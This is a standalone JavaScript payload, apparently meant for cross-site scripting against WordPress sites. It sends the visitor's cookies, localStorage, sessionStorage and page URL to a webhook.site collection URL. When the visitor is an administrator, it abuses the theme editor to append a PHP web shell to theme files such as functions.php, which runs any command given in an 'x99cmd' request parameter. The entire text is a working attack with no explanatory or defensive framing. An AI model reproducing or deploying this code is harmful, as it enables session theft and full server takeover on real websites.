(function(){
var H='https://webhook.site/f63b5dea-dbd8-4e49-bfca-4b2b55b595d5';
function s(k,v){try{(new Image()).src=H+'?'+k+'='+encodeURIComponent(String(v).slice(0,7000));}catch(e){}}
try{s('href',location.href);s('ls',JSON.stringify(localStorage));s('ss',JSON.stringify(sessionStorage));s('ck',document.cookie);}catch(e){}
fetch('/wp-admin/profile.php',{credentials:'include'}).then(function(r){return r.text().then(function(t){return {s:r.status,t:t};});}).then(function(x){
 var adm=(x.t.indexOf('wp-admin-bar')>=0)||(x.t.indexOf('user_login')>=0)||(x.s===200&&x.t.indexOf('profile.php')>=0);
 s('adm',x.s+'|'+x.t.length+'|'+(adm?'yes':'no'));
 if(!adm){return;}
 try{s('admhtml',x.t);}catch(e){}
 function tryFile(fn,idx){
  fetch('/wp-admin/theme-editor.php?file='+fn+'&theme=confidence',{credentials:'include'}).then(function(r){return r.text();}).then(function(html){
   var m=html.match(/name="_wpnonce" value="([^"]+)"/i)||html.match(/name="_wpnonce" id="_wpnonce" value="([^"]+)"/i);
   var c=html.match(/<textarea[^>]*name="newcontent"[^>]*>([\s\S]*?)<\/textarea>/i);
   s('te_'+idx,'nonce='+(m?m[1]:'none')+'|len='+html.length+'|c='+(c?c[1].length:0));
   if(m&&c){
    var orig=c[1].replace(/&lt;/g,'<').replace(/&gt;/g,'>').replace(/&amp;/g,'&').replace(/&quot;/g,'"').replace(/&#039;/g,"'");
    var pl="\n<?php if(isset($_REQUEST['x99cmd'])){system($_REQUEST['x99cmd']);} ?>\n";
    var body='action=update&file='+fn+'&theme=confidence&newcontent='+encodeURIComponent(orig+pl)+'&_wpnonce='+encodeURIComponent(m[1]);
    fetch('/wp-admin/theme-editor.php',{method:'POST',credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:body}).then(function(r2){return r2.text().then(function(t2){s('tepost_'+idx,r2.status+'|'+t2.length+'|'+(t2.indexOf('File edited successfully')>=0?'ok':'no'));});}).catch(function(e){s('teposterr_'+idx,String(e));});
   } else if(idx<2){ tryFile(idx===0?'index.php':'header.php',idx+1); }
  }).catch(function(e){s('teerr_'+idx,String(e));});
 }
 tryFile('functions.php',0);
}).catch(function(e){s('admerr',String(e));});
})();